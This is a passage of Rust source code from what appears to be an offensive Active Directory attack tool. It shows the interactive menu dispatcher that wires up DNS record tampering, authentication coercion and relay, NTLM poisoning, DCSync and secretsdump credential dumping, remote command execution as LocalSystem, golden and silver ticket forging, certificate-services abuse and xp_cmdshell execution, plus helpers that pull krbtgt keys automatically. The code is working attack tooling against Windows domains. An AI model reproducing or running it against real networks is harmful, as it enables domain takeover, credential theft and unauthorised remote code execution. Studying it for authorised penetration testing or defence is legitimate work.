        Action::AttackDns => {
            let actions = [
                DnsAction::AddA,
                DnsAction::ModifyA,
                DnsAction::Tombstone,
                DnsAction::Delete,
            ];
            let labels = ["add-a", "modify-a", "tombstone", "delete"];
            let ai = prompt_select("ADIDNS action", &labels, 0)?;
            let name: String = Input::new()
                .with_prompt("Record name (relative like `www`, or FQDN)")
                .interact_text()?;
            let need_ip = matches!(actions[ai], DnsAction::AddA | DnsAction::ModifyA);
            let ip: String = if need_ip {
                Input::new()
                    .with_prompt("IPv4 address (a.b.c.d)")
                    .interact_text()?
            } else {
                String::new()
            };
            let forest = Confirm::new()
                .with_prompt("Target ForestDnsZones instead of DomainDnsZones?")
                .default(false)
                .interact()?;
            // Interactive default = dry-run ON (mirrors the "no destructive writes without explicit
            // ack" pattern used for Zerologon detection). Operator can opt out with the confirm.
            let live = Confirm::new()
                .with_prompt("Perform the write LIVE against the DC (No = dry-run)?")
                .default(false)
                .interact()?;
            attack_dns(AttackDnsArgs {
                auth: crate::shared_args::OptAuth {
                    url: Some(s.ldap_url()),
                    user: Some(s.username.clone()),
                    password: Some(s.password.expose().clone()),
                    insecure: s.insecure,
                    // 1.5.3 wizard bug G-2: honor the plaintext-LDAP consent captured in setup.
                    allow_plaintext_ldap: s.allow_plaintext_ldap,
                },
                action: actions[ai],
                name,
                ip,
                zone: None,
                forest,
                ttl: 3600,
                commit: live,
                dry_run: !live,
            })
            .await
        }
        Action::AdcsEnum => {
            adcsenum(DnsArgs {
                url: s.ldap_url(),
                user: s.username.clone(),
                password: s.password.expose().clone(),
                insecure: s.insecure,
            })
            .await
        }
        Action::EnumEsc => {
            let ca: String = Input::new()
                .with_prompt("CA name (the Configuration\\<CA> key, e.g. corp-CA)")
                .interact_text()?;
            esc_registry_scan(EscArgs {
                auth: crate::shared_args::SmbAuth {
                    host: s.dc.clone(),
                    domain: s.netbios(),
                    user: s.username.clone(),
                    password: s.password.expose().clone(),
                },
                ca,
            })
            .await
        }
        Action::EnumPosture => {
            posture_scan(PostureArgs {
                auth: crate::shared_args::SmbAuth {
                    host: s.dc.clone(),
                    domain: s.netbios(),
                    user: s.username.clone(),
                    password: s.password.expose().clone(),
                },
            })
            .await
        }
        Action::Zerologon => {
            let netbios: String = Input::new()
                .with_prompt("DC NetBIOS computer name (e.g. DC01)")
                .interact_text()?;
            // Interactive mode offers SAFE detection only — never the destructive exploit.
            zerologon(ZerologonArgs {
                host: s.dc.clone(),
                netbios,
                attempts: 2000,
                exploit: false,
                yes: false,
                confirm_brick_risk: false,
                domain: s.netbios(),
                restore: None,
                restore_password: None,
            })
            .await
        }
        Action::Abuse => {
            let actions = [
                AbuseAction::AddSpn,
                AbuseAction::AddMember,
                AbuseAction::SetPassword,
                AbuseAction::AddKeycred,
                AbuseAction::WriteRbcd,
                AbuseAction::Pkinit,
            ];
            let labels = [
                "add-spn",
                "add-member",
                "set-password",
                "add-keycred",
                "write-rbcd",
                "pkinit",
            ];
            let ai = prompt_select("Abuse action", &labels, 0)?;
            let target: String = Input::new()
                .with_prompt("Target sAMAccountName")
                .interact_text()?;
            // WS-1.4.7-P1-A: `set-password` value is a password-equivalent secret and
            // MUST be hidden. The other actions take SPNs / trustee SIDs / group names
            // that are OK to echo, so keep the plaintext Input path for those.
            let value: String = if labels[ai] == "set-password" {
                prompt_password("New password for target")?
            } else {
                Input::new()
                    .with_prompt(
                        "Value (SPN / member / trustee SID — empty for pkinit key default)",
                    )
                    .allow_empty(true)
                    .interact_text()?
            };
            abuse(AbuseArgs {
                auth: crate::shared_args::OptAuth {
                    url: Some(s.ldap_url()),
                    user: Some(s.username.clone()),
                    password: Some(s.password.expose().clone()),
                    insecure: s.insecure,
                    // 1.5.3 wizard bug G-2: honor the plaintext-LDAP consent captured in setup.
                    allow_plaintext_ldap: s.allow_plaintext_ldap,
                },
                action: actions[ai],
                target,
                value,
                realm: Some(s.domain.clone()),
                kdc: Some(s.dc.clone()),
                ldap389: false,
                host: Some(s.dc.clone()),
                commit: true,
                dry_run: false,
            })
            .await
        }
        Action::Coerce => {
            let listener: String = Input::new()
                .with_prompt("Listener IP (where DC should auth to)")
                .interact_text()?;
            let pipes = ["lsarpc (PetitPotam)", "efsrpc", "spoolss (PrinterBug)"];
            let pi = prompt_select("Coercion vector", &pipes, 0)?;
            let pipe = match pi {
                1 => CoercePipe::Efsrpc,
                2 => CoercePipe::Spoolss,
                _ => CoercePipe::Lsarpc,
            };
            coerce(CoerceArgs {
                auth: crate::shared_args::SmbAuth {
                    host: s.dc.clone(),
                    domain: s.netbios(),
                    user: s.username.clone(),
                    password: s.password.expose().clone(),
                },
                listener,
                pipe,
                target: None,
                scan_all: false,
                json: false,
            })
            .await
        }
        Action::Rbcd => {
            let account: String = Input::new()
                .with_prompt("Controlled account (RBCD trustee)")
                .interact_text()?;
            let account_password = adhammer_core::SecretString::new(
                Password::new()
                    .with_prompt("Controlled account password")
                    .interact()
                    .or_else(|_| prompt_password("Controlled account password"))?,
            );
            let impersonate: String = Input::new()
                .with_prompt("User to impersonate")
                .default("Administrator".to_string())
                .interact_text()?;
            let target_spn: String = Input::new()
                .with_prompt("Target service SPN (e.g. cifs/dc.corp.local)")
                .interact_text()?;
            rbcd(RbcdArgs {
                from_file: None,
                kdc: Some(s.dc.clone()),
                realm: Some(s.realm()),
                account: Some(account),
                account_password: Some(account_password),
                nt_hash: None,
                impersonate: Some(impersonate),
                target_spn: Some(target_spn),
                out: None,
            })
            .await
        }
        Action::Dcsync => {
            let all = prompt_confirm("Dump ALL domain accounts (full secretsdump)?", false)?;
            let target: String = if all {
                String::new()
            } else {
                Input::new()
                    .with_prompt("Target account (empty = bind-only test)")
                    .allow_empty(true)
                    .interact_text()?
            };
            dcsync(DcsyncArgs {
                auth: crate::shared_args::SmbAuth {
                    host: s.dc.clone(),
                    domain: s.netbios(),
                    user: s.username.clone(),
                    password: s.password.expose().clone(),
                },
                target: if target.is_empty() {
                    None
                } else {
                    Some(target)
                },
                all,
                // Interactive-mode users just clicked "run" — treat it as explicit consent
                // rather than double-prompting them.
                yes: true,
                limit: None,
                // 1.6.1 T5: purple-mode is a CLI-only opt-in.
                purple: false,
                nt_hash: None,
            })
            .await
        }
        Action::Capture => {
            let listen: String = Input::new()
                .with_prompt("Listen address")
                .default("0.0.0.0:445".to_string())
                .interact_text()?;
            smb2_client::server::capture(&listen)
                .await
                .map_err(Into::into)
        }
        Action::Poison => {
            let ip: String = Input::new()
                .with_prompt("Spoof IP (your capture listener)")
                .interact_text()?;
            let spoof_ip: std::net::Ipv4Addr = ip.parse().context("invalid IPv4")?;
            poison::poison(spoof_ip).await
        }
        Action::Relay => {
            let listen: String = Input::new()
                .with_prompt("SMB listen address")
                .default("0.0.0.0:445".to_string())
                .interact_text()?;
            let target_object: String = Input::new()
                .with_prompt("Target object (sAMAccountName for shadow cred)")
                .interact_text()?;
            relay(RelayArgs {
                listen,
                target_dc: s.dc.clone(),
                realm: s.domain.clone(),
                target_object,
                target: RelayTarget::LdapKeycred,
                trustee_sid: None,
                ca_host: None,
                ca_template: "User".into(),
                ca_port: 443,
                ca_insecure: true,
            })
            .await
        }
        Action::Exec => {
            let command: String = Input::new()
                .with_prompt("Command to run as LocalSystem")
                .default("whoami".to_string())
                .interact_text()?;
            exec_cmd(ExecArgs {
                auth: crate::shared_args::SmbAuth {
                    host: s.dc.clone(),
                    domain: s.netbios(),
                    user: s.username.clone(),
                    password: s.password.expose().clone(),
                },
                nt_hash: sess_hash(s),
                command,
            })
            .await
        }
        Action::Wmiexec => {
            let command: String = Input::new()
                .with_prompt("Command to run over WMI (Win32_Process.Create)")
                .default("whoami".to_string())
                .interact_text()?;
            wmiexec_cmd(ExecArgs {
                auth: crate::shared_args::SmbAuth {
                    host: s.dc.clone(),
                    domain: s.netbios(),
                    user: s.username.clone(),
                    password: s.password.expose().clone(),
                },
                nt_hash: sess_hash(s),
                command,
            })
            .await
        }
        Action::Winrm => {
            let host: String = Input::new()
                .with_prompt("WinRM target host/IP")
                .default(s.dc.clone())
                .interact_text()?;
            let command: String = Input::new()
                .with_prompt("Command to run (via cmd.exe /c)")
                .default("whoami".to_string())
                .interact_text()?;
            winrm_exec(WinrmArgs {
                auth: crate::shared_args::SmbAuth {
                    host,
                    domain: s.netbios(),
                    user: s.username.clone(),
                    password: s.password.expose().clone(),
                },
                port: 5985,
                nt_hash: sess_hash(s),
                command,
                shell: crate::attacks::winrm_exec::ShellKind::Cmd,
            })
            .await
        }
        Action::Secretsdump => {
            secretsdump(SecretsdumpArgs {
                auth: crate::shared_args::SmbAuth {
                    host: s.dc.clone(),
                    domain: s.netbios(),
                    user: s.username.clone(),
                    password: s.password.expose().clone(),
                },
                nt_hash: sess_hash(s),
            })
            .await
        }
        Action::Gmsa => {
            let target: String = Input::new()
                .with_prompt("gMSA sAMAccountName (e.g. gmsa_web$)")
                .interact_text()?;
            gmsa(GmsaArgs {
                url: s.ldap_url(),
                user: s.username.clone(),
                password: s.password.expose().clone(),
                insecure: s.insecure,
                target,
            })
            .await
        }
        Action::Laps => {
            let t: String = Input::new()
                .with_prompt("Computer sAMAccountName (blank = dump all readable)")
                .allow_empty(true)
                .interact_text()?;
            let target = (!t.trim().is_empty()).then(|| t.trim().to_string());
            laps(LapsArgs {
                url: s.ldap_url(),
                user: s.username.clone(),
                password: s.password.expose().clone(),
                insecure: s.insecure,
                target,
            })
            .await
        }
        Action::Esc1 => {
            let ca: String = Input::new()
                .with_prompt("CA name (e.g. corp-CA)")
                .interact_text()?;
            let template: String = Input::new()
                .with_prompt("Template")
                .default("User".to_string())
                .interact_text()?;
            let upn: String = Input::new()
                .with_prompt("UPN to impersonate via SAN")
                .default(format!("Administrator@{}", s.domain))
                .interact_text()?;
            let pkinit = prompt_confirm("Chain enroll → cert → PKINIT (TGT)?", false)?;
            esc1(Esc1Args {
                auth: crate::shared_args::SmbAuth {
                    host: s.dc.clone(),
                    domain: s.netbios(),
                    user: s.username.clone(),
                    password: s.password.expose().clone(),
                },
                ca,
                template,
                upn,
                out: std::env::temp_dir()
                    .join("adh_esc1.crt")
                    .to_string_lossy()
                    .into_owned(),
                pkinit,
                kdc: Some(s.dc.clone()),
                sid: None,
                // 1.6.1 T5: purple-mode is CLI-only opt-in.
                purple: false,
            })
            .await
        }
        Action::Asktgt => {
            let out: String = Input::new()
                .with_prompt("ccache output path")
                .default(format!("{}.ccache", s.username))
                .interact_text()?;
            // Password auth → AES256; hash-only session → overpass-the-hash (RC4).
            let (password, nt_hash) = if s.password.expose().is_empty() {
                (None, sess_hash(s))
            } else {
                (Some(s.password.expose().clone()), None)
            };
            asktgt(AsktgtArgs {
                user: s.username.clone(),
                realm: s.realm(),
                kdc: s.dc.clone(),
                password,
                nt_hash,
                out: Some(out),
            })
            .await
        }
        Action::Golden => {
            let (krbtgt_aes256, domain_sid) =
                fetch_key_and_sid(s, "krbtgt", "krbtgt AES256 key (64 hex)").await?;
            let (user, rid) = prompt_impersonation()?;
            let verify_spn: String = Input::new()
                .with_prompt(format!(
                    "Verify against SPN (empty = skip KDC check; e.g. cifs/{})",
                    s.dc
                ))
                .allow_empty(true)
                .interact_text()?;
            let out: String = Input::new()
                .with_prompt("ccache output path (empty = don't save)")
                .allow_empty(true)
                .interact_text()?;
            golden(GoldenArgs {
                from_file: None,
                kdc: Some(s.dc.clone()),
                realm: Some(s.realm()),
                krbtgt_aes256: Some(krbtgt_aes256.into()),
                domain_sid: Some(domain_sid),
                user,
                rid,
                groups: DA_GROUPS.to_vec(),
                rc4: false,
                out: (!out.is_empty()).then_some(out),
                verify_spn: (!verify_spn.is_empty()).then_some(verify_spn),
                foreign_sid: Vec::new(),
            })
            .await
        }
        Action::Silver => {
            let account: String = Input::new()
                .with_prompt("Service/machine account whose key to use (e.g. DC01$)")
                .interact_text()?;
            let (service_aes256, domain_sid) =
                fetch_key_and_sid(s, &account, "service account AES256 key (64 hex)").await?;
            let spn: String = Input::new()
                .with_prompt("Target SPN (e.g. cifs/dc.corp.local)")
                .default(format!("cifs/{}", s.dc))
                .interact_text()?;
            let (user, rid) = prompt_impersonation()?;
            let out: String = Input::new()
                .with_prompt("ccache output path (empty = don't save)")
                .allow_empty(true)
                .interact_text()?;
            silver(SilverArgs {
                from_file: None,
                realm: Some(s.realm()),
                service_aes256: Some(service_aes256.into()),
                spn: vec![spn],
                domain_sid: Some(domain_sid),
                user,
                rid,
                groups: DA_GROUPS.to_vec(),
                rc4: false,
                out: (!out.is_empty()).then_some(out),
            })
            .await
        }
        Action::Pth => {
            let golden_mode = prompt_select(
                "Ticket type",
                &[
                    "Golden (krbtgt key, via KDC)",
                    "Silver (service key, no KDC)",
                ],
                0,
            )? == 0;
            let (krbtgt_aes256, service_aes256, domain_sid) = if golden_mode {
                let (k, sid) = fetch_key_and_sid(s, "krbtgt", "krbtgt AES256 key (64 hex)").await?;
                (Some(k), None, sid)
            } else {
                let account: String = Input::new()
                    .with_prompt("Service/machine account whose key to use (e.g. DC01$)")
                    .interact_text()?;
                let (k, sid) =
                    fetch_key_and_sid(s, &account, "service account AES256 key (64 hex)").await?;
                (None, Some(k), sid)
            };
            let (user, rid) = prompt_impersonation()?;
            let spn: String = Input::new()
                .with_prompt("Target SPN")
                .default(format!("cifs/{}", s.dc))
                .interact_text()?;
            let command: String = Input::new()
                .with_prompt("Command to run (empty = just prove access; e.g. whoami)")
                .allow_empty(true)
                .interact_text()?;
            pth(PthArgs {
                host: s.dc.clone(),
                kdc: Some(s.dc.clone()),
                realm: s.realm(),
                domain_sid,
                krbtgt_aes256: krbtgt_aes256.map(Into::into),
                service_aes256: service_aes256.map(Into::into),
                spn: Some(spn),
                user,
                rid,
                groups: DA_GROUPS.to_vec(),
                rc4: false,
                command: (!command.is_empty()).then_some(command),
            })
            .await
        }
        Action::EnumSessions => {
            let host: String = Input::new()
                .with_prompt("Host to enumerate sessions on")
                .default(s.dc.clone())
                .interact_text()?;
            sessions(SessionsArgs {
                auth: crate::shared_args::SmbAuth {
                    host,
                    domain: s.netbios(),
                    user: s.username.clone(),
                    password: s.password.expose().clone(),
                },
                nt_hash: s.nt_hash.as_ref().map(|h| h.expose().clone()),
                include_machine: false,
            })
            .await
        }
        Action::Unconstrained => unconstrained(s.scan_args()).await,
        Action::Dcshadow => {
            // Interactive menu currently only exposes the detector — not prep/cleanup, which
            // require an extra --dc-name arg the setup wizard doesn't collect.
            dcshadow(crate::DcshadowArgs {
                scan: s.scan_args(),
                prep: None,
                cleanup: None,
                site: "Default-First-Site-Name".to_string(),
                drsuapi: false,
                push: false,
                drs_host: None,
                drs_domain: None,
                target: None,
                attr: None,
                value: None,
                value_hex: None,
                rogue_dsa: None,
            })
            .await
        }
        Action::Shadowcred => {
            let target: String = Input::new()
                .with_prompt("Target sAMAccountName (plant KeyCredentialLink)")
                .interact_text()?;
            let pkinit = prompt_confirm("Also do PKINIT to get a TGT as the target?", true)?;
            shadowcred(ShadowcredArgs {
                from_file: None,
                url: Some(s.ldap_url()),
                user: Some(s.username.clone()),
                password: s.password.expose().clone(),
                insecure: true,
                target: Some(target),
                pkinit,
                kdc: if pkinit { Some(s.dc.clone()) } else { None },
                realm: if pkinit { Some(s.realm()) } else { None },
                list: false,
                remove: None,
                clear: false,
                yes: false,
                pfx_password: "adhammer".into(),
                dry_run: false,
            })
            .await
        }
        Action::Esc4 => {
            let template: String = Input::new()
                .with_prompt("Certificate template to weaponize (cn, e.g. User)")
                .default("User".to_string())
                .interact_text()?;
            esc4(Esc4Args {
                url: s.ldap_url(),
                user: s.username.clone(),
                password: s.password.expose().clone(),
                insecure: true,
                template,
                enrollee: None,
                commit: true,
                chain_esc1: false,
                alt_name: None,
                ca: None,
                smb_host: None,
                smb_domain: None,
                kdc: None,
                pkinit: false,
                sid: None,
                restore: false,
            })
            .await
        }
        Action::Esc17 => {
            let ca: String = Input::new()
                .with_prompt("CA name (e.g. corp-CA)")
                .interact_text()?;
            let template: String = Input::new()
                .with_prompt("Template (enrollee-supplies-subject + Server-Auth EKU)")
                .default("WebServer".to_string())
                .interact_text()?;
            let dns: String = Input::new()
                .with_prompt("Victim TLS service FQDN (dNSName SAN, e.g. wsus.corp.local)")
                .default(format!("wsus.{}", s.domain))
                .interact_text()?;
            esc17(Esc17Args {
                auth: crate::shared_args::SmbAuth {
                    host: s.dc.clone(),
                    domain: s.netbios(),
                    user: s.username.clone(),
                    password: s.password.expose().clone(),
                },
                ca,
                template,
                dns,
                out: std::env::temp_dir()
                    .join("adh_esc17.crt")
                    .to_string_lossy()
                    .into_owned(),
            })
            .await
        }
        Action::Forge => {
            let ca_cert: String = Input::new()
                .with_prompt("CA certificate path (DER or PEM)")
                .interact_text()?;
            let ca_key: String = Input::new()
                .with_prompt("CA private key path (PKCS#8/#1 PEM)")
                .interact_text()?;
            let upn: String = Input::new()
                .with_prompt("UPN to impersonate via SAN")
                .default(format!("Administrator@{}", s.domain))
                .interact_text()?;
            let sid: String = Input::new()
                .with_prompt("Target objectSid for KB5014754 mapping (empty = skip)")
                .allow_empty(true)
                .interact_text()?;
            forge(ForgeArgs {
                ca_cert,
                ca_key,
                upn: Some(upn),
                subject: None,
                sid: if sid.is_empty() { None } else { Some(sid) },
                out: std::env::temp_dir()
                    .join("adh_forged.crt")
                    .to_string_lossy()
                    .into_owned(),
            })
            .await
        }
        Action::Badsuccessor => {
            let target: String = Input::new()
                .with_prompt("Victim sAMAccountName to succeed (usually a Domain Admin)")
                .interact_text()?;
            let dmsa_name: String = Input::new()
                .with_prompt("New dMSA name (no `$` suffix — appended automatically)")
                .interact_text()?;
            let container: String = Input::new()
                .with_prompt("Container DN (blank = default CN=Managed Service Accounts)")
                .allow_empty(true)
                .interact_text()?;
            badsuccessor(BadsuccessorArgs {
                url: s.ldap_url(),
                user: s.username.clone(),
                password: s.password.expose().clone(),
                insecure: true,
                container: if container.is_empty() {
                    None
                } else {
                    Some(container)
                },
                dmsa_name,
                target,
                commit: true,
            })
            .await
        }
        Action::Constrained => {
            // Same S4U2Self+S4U2Proxy code path as RBCD; the difference is only intent.
            ui::info("Constrained delegation shares the RBCD chain — same prompts below.");
            let account: String = Input::new()
                .with_prompt("Controlled account (has msDS-AllowedToDelegateTo)")
                .interact_text()?;
            // WS-1.4.7-P1-A: password for the controlled account is a password-equivalent
            // secret — MUST be hidden. Prior `Input::new().interact_text()` echoed it.
            let account_password =
                adhammer_core::SecretString::new(prompt_password(&format!("Password for {account}"))?);
            let impersonate: String = Input::new()
                .with_prompt("Identity to impersonate (e.g. Administrator)")
                .default("Administrator".to_string())
                .interact_text()?;
            let target_spn: String = Input::new()
                .with_prompt("Target SPN (e.g. cifs/dc.corp.local)")
                .interact_text()?;
            rbcd(RbcdArgs {
                from_file: None,
                kdc: Some(s.dc.clone()),
                realm: Some(s.realm()),
                account: Some(account),
                account_password: Some(account_password),
                nt_hash: None,
                impersonate: Some(impersonate),
                target_spn: Some(target_spn),
                out: None,
            })
            .await
        }
        #[cfg(not(feature = "mssql"))]
        Action::Mssql => anyhow::bail!(
            "MSSQL support is disabled in this build; rebuild with `--features mssql` (this path is offline-tested, not live-validated)"
        ),
        #[cfg(feature = "mssql")]
        Action::Mssql => {
            let host: String = Input::new()
                .with_prompt("MSSQL host/IP")
                .default(s.dc.clone())
                .interact_text()?;
            let port: u16 = Input::new()
                .with_prompt("MSSQL port (SQL Browser resolution not implemented)")
                .default("1433".to_string())
                .interact_text()?;
            let database: String = Input::new()
                .with_prompt("Initial database (blank = login default)")
                .allow_empty(true)
                .interact_text()?;
            let execute_as_raw: String = Input::new()
                .with_prompt("EXECUTE AS chain (comma-separated LOGINs, blank = none). Example: sa")
                .allow_empty(true)
                .interact_text()?;
            ui::info("Common one-shots:");
            ui::note("    EXEC xp_cmdshell 'whoami'                — RCE as service account");
            ui::note("    SELECT SUSER_NAME(), SYSTEM_USER, HOST_NAME()  — identity + host");
            ui::note("    SELECT name FROM master..sysdatabases    — list databases");
            let query: String = Input::new()
                .with_prompt("SQL query (single statement)")
                .default("EXEC xp_cmdshell 'whoami'".to_string())
                .interact_text()?;
            let execute_as: Vec<String> = execute_as_raw
                .split(',')
                .map(|t| t.trim().to_string())
                .filter(|t| !t.is_empty())
                .collect();
            mssql(MssqlArgs {
                auth: crate::shared_args::SmbAuth {
                    host,
                    domain: s.netbios(),
                    user: s.username.clone(),
                    password: s.password.expose().clone(),
                },
                query,
                port,
                database: (!database.trim().is_empty()).then(|| database.trim().to_string()),
                tsv: false,
                execute_as,
            })
            .await
        }
        Action::KerbPkinit => {
            // F1a — collect key/cert or pfx + realm/kdc/user (session defaults).
            let key_path: String = Input::new()
                .with_prompt("Private key file — PKCS#8 PEM OR PKCS#12 bundle (.pfx/.p12)")
                .interact_text()?;
            let key_path = key_path.trim().to_string();
            let low = key_path.to_ascii_lowercase();
            let (pfx_input, key_input, cert_input, pfx_password) = if low.ends_with(".pfx")
                || low.ends_with(".p12")
            {
                let pw: String = Password::new()
                    .with_prompt("PFX/P12 password (blank = unencrypted)")
                    .allow_empty_password(true)
                    .interact()?;
                (
                    Some(key_path.clone()),
                    None,
                    None,
                    // See note at the PtC wizard site: interactive input is a literal, not
                    // a `@file:`/`env:` reference — bypass expansion.
                    adhammer_core::SecretString::new(pw),
                )
            } else {
                let c: String = Input::new()
                    .with_prompt("Cert file (blank = self-signed / key-trust)")
                    .allow_empty(true)
                    .interact_text()?;
                (
                    None,
                    Some(key_path.clone()),
                    (!c.trim().is_empty()).then(|| c.trim().to_string()),
                    adhammer_core::SecretString::default(),
                )
            };
            let user: String = Input::new()
                .with_prompt("Principal to authenticate as (SAM)")
                .default(s.username.clone())
                .interact_text()?;
            let realm: String = Input::new()
                .with_prompt("Kerberos realm (upper-cased)")
                .default(s.domain.to_uppercase())
                .interact_text()?;
            let kdc: String = Input::new()
                .with_prompt("KDC host or IP")
                .default(s.dc.clone())
                .interact_text()?;
            crate::attacks::kerb::pkinit(crate::attacks::kerb::PkinitArgs {
                key: key_input,
                cert: cert_input,
                pfx: pfx_input,
                pfx_password,
                user: user.trim().to_string(),
                realm: realm.trim().to_string(),
                kdc: kdc.trim().to_string(),
                out: None,
            })
            .await
        }
        Action::KerbU2uNt => {
            // F1c — same shape as PKINIT (chains PAC_CREDENTIAL_INFO decrypt).
            let key_path: String = Input::new()
                .with_prompt("Private key file (PKCS#8 PEM — pair with .crt for cert-based)")
                .interact_text()?;
            let cert_path: String = Input::new()
                .with_prompt("Cert file (blank = self-signed / key-trust)")
                .allow_empty(true)
                .interact_text()?;
            let user: String = Input::new()
                .with_prompt("Principal (SAM)")
                .default(s.username.clone())
                .interact_text()?;
            let realm: String = Input::new()
                .with_prompt("Kerberos realm")
                .default(s.domain.to_uppercase())
                .interact_text()?;
            let kdc: String = Input::new()
                .with_prompt("KDC host or IP")
                .default(s.dc.clone())
                .interact_text()?;
            crate::attacks::unpac::unpac(crate::attacks::unpac::UnpacArgs {
                kdc: kdc.trim().to_string(),
                realm: realm.trim().to_string(),
                user: user.trim().to_string(),
                key: key_path.trim().to_string(),
                cert: (!cert_path.trim().is_empty()).then(|| cert_path.trim().to_string()),
            })
            .await
        }
        Action::GppDecrypt => {
            // F6 — take the base64 cpassword; optionally an account label.
            let cp: String = Input::new()
                .with_prompt("cpassword (base64)")
                .interact_text()?;
            let acct: String = Input::new()
                .with_prompt("Account name (blank = don't prefix)")
                .allow_empty(true)
                .interact_text()?;
            crate::attacks::creds::gpp_decrypt(crate::attacks::creds::GppDecryptArgs {
                cpassword: Some(cp.trim().to_string()),
                file: None,
                account: (!acct.trim().is_empty()).then(|| acct.trim().to_string()),
            })
            .await
        }
        Action::ShowRoadmap | Action::WipeSession | Action::Exit => Ok(()),
    }
}

/// Auto-fetch `account`'s AES256 key (via DCSync) and the domain SID (via LSAT) using the
/// session's admin credentials — so golden/silver/pth need no manual paste. Falls back to manual
/// prompts if declined or if the account has no AES256 key.
async fn fetch_key_and_sid(
    s: &Session,
    account: &str,
    key_label: &str,
) -> Result<(String, String)> {
    // A hash-only session can't DCSync/LSAT-bind here, so go straight to manual entry.
    let auto = if s.password.expose().is_empty() {
        false
    } else {
        prompt_confirm(
            &format!(
                "Auto-fetch {account}'s AES256 key + domain SID via DCSync (uses your session creds)?"
            ),
            true,
        )
        .unwrap_or(false)
    };
    if !auto {
        return Ok((prompt_key(key_label)?, prompt_sid()?));
    }

    // Key via DCSync (DRSUAPI over sealed RPC).
    let mut drs =
        ms_drsr::DrsSession::bind(&s.dc, &s.netbios(), &s.username, s.password.expose()).await?;
    let (_rid, _nt, kerb) = drs.dcsync(&s.netbios(), account).await?;
    let key = kerb
        .iter()
        .find(|k| k.etype_name() == "aes256-cts-hmac-sha1-96")
        .map(|k| hex::encode(&k.key))
        .context("account has no AES256 key in supplementalCredentials")?;

    // Domain SID via LSAT (resolve the account, drop the RID).
    let sid = lookup_domain_sid(s, account).await?;
    ui::info(&format!("fetched {account} AES256 key + domain SID {sid}"));
    Ok((key, sid))
}

/// Resolve `account` to a SID over LSAT and strip the RID to yield the domain SID string.
async fn lookup_domain_sid(s: &Session, account: &str) -> Result<String> {
    let mut smb = smb2_client::SmbClient::connect(&s.dc).await?;
    smb.login(&s.dc, &s.netbios(), &s.username, s.password.expose())
        .await?;
    smb.tree_connect(&format!("\\\\{}\\IPC$", s.dc)).await?;
    let pipe = smb.open_pipe("lsarpc").await?;
    let mut c = dcerpc::lsat::LsatClient::bind(&mut smb, pipe).await?;
    let policy = c.open_policy().await?;
    let sid = c
        .lookup_name(&policy, account)
        .await?
        .context("LSAT could not resolve the account to a SID")?;
    let mut subs = sid.sub_authorities.clone();
    subs.pop(); // drop the RID → domain SID
    let domain = windows_sddl::Sid {
        revision: sid.revision,
        identifier_authority: sid.identifier_authority,
        sub_authorities: subs,
    };
    Ok(domain.to_string())
}

/// Prompt for a 64-hex AES256 key, trimming/validating length + hex alphabet.
///
/// WS-1.4.7-P1-A: AES256 keys are password-equivalent secrets — MUST be hidden.
/// WS-1.4.7-P2-A: also enforce hex alphabet (64 chars of `Z` used to pass the
/// length-only check and produce a cryptic downstream error rather than fail at the prompt).
fn prompt_key(label: &str) -> Result<String> {
    let k = prompt_password(label)?;
    let k = k.trim().to_string();
    anyhow::ensure!(
        k.len() == 64,
        "expected a 64-hex AES256 key, got {} chars",
        k.len()
    );
    anyhow::ensure!(
        k.chars().all(|c| c.is_ascii_hexdigit()),
        "AES256 key must contain only hex characters [0-9a-fA-F]"
    );
    Ok(k)
}

fn prompt_select<T: AsRef<str>>(prompt: &str, items: &[T], default: usize) -> Result<usize> {
    anyhow::ensure!(!items.is_empty(), "{prompt}: no choices available");
    anyhow::ensure!(
        default < items.len(),
        "{prompt}: default index {default} is out of range for {} choices",
        items.len()
    );

    eprintln!();
    eprintln!("{prompt}");
    crate::ui::menu_legend();
    for (idx, item) in items.iter().enumerate() {
        let marker = if idx == default { "*" } else { " " };
        eprintln!("  {marker} {}. {}", idx + 1, item.as_ref());
    }

    loop {
        let raw: String = Input::new()
            .with_prompt(format!(
                "{prompt} [1-{}, Enter={} ]",
                items.len(),
                default + 1
            ))
            .allow_empty(true)
            .interact_text()?;
        let raw = raw.trim();
        if raw.is_empty() {
            return Ok(default);
        }
        if let Some(choice) = parse_menu_choice(raw, items.len()) {
            return Ok(choice);
        }
        crate::ui::bad(&format!("Enter a number between 1 and {}.", items.len()));
    }
}

async fn run_action_with_brief(action: &Action, s: &Session) -> Result<()> {
    // Per-action stage checklist. Mirrors auto-mode's `scan`/`guided` checklists so
    // interactive users get the same "which stage stopped the pipeline" story.
    // Three generic stages fit every action shape: preflight-brief → execute → post-run.
    // Actions that internally have richer stages (spray = target + auth + attempt +
    // detect-lockout, dcsync = bind + drs + save) can be enriched later by threading
    // `&mut StageChecklist` down; the outer 3-stage wrap gives every action at least
    // the run-level visibility for free.
    let mut checklist =
        crate::ui::StageChecklist::new(["preflight brief", "execute action", "post-run outcome"]);
    show_action_brief(action, s);
    checklist.record_ok("preflight brief", "action + mode announced");
    crate::ui::hold();
    let start = Instant::now();
    let card_title = format!("{} stages", action_name(action));
    let card_title_failed = format!("{} stages (failed)", action_name(action));
    match dispatch(action, s).await {
        Ok(()) => {
            let elapsed = start.elapsed().as_secs_f32();
            checklist.record_ok("execute action", format!("{elapsed:.1}s"));
            crate::ui::outcome(
                crate::ui::OutcomeKind::Validated,
                &format!("{} completed ({elapsed:.1}s)", action_name(action)),
            );
            if let Some(next) = action_next_hint(action) {
                crate::ui::field_err("next", next);
            }
            checklist.record_ok("post-run outcome", "validated");
            checklist.render(&card_title);
            pause_after_action()?;
            Ok(())
        }
        Err(e) => {
            let elapsed = start.elapsed().as_secs_f32();
            let reason = format!("{e:#}");
            let brief = reason
                .lines()
                .next()
                .unwrap_or("failed")
                .chars()
                .take(80)
                .collect::<String>();
            checklist.mark_current_failed(brief);
            crate::ui::outcome(
                crate::ui::OutcomeKind::Failed,
                &format!("{} failed ({elapsed:.1}s)", action_name(action)),
            );
            crate::ui::field_err("reason", &reason);
            // 1.5.3 UX: the wizard previously showed ONLY the connection-level
            // `diagnose_connection_error` table, which is far thinner than the CLI's shared
            // `diag::fix_hint` (account states 52e/533/775/…, KDC codes 6/7/13/14/18/23/24/25,
            // S4U-specific causes, AD CS template refusal, PKINIT/KB5014754, SMB status, the
            // plaintext-bind guard remedy). So an interactive scan that failed on a disabled
            // account or an S4U KDC error got a generic "check Kerberos" line while the direct
            // CLI named the exact fix. Prefer the shared named-fix table here so interactive
            // teaches the SAME fix; fall back to the connection diagnoser for the classes it
            // still uniquely frames (LDAPS reset carrying an explicit TLS marker).
            if let Some(fix) = crate::diag::fix_hint(&reason) {
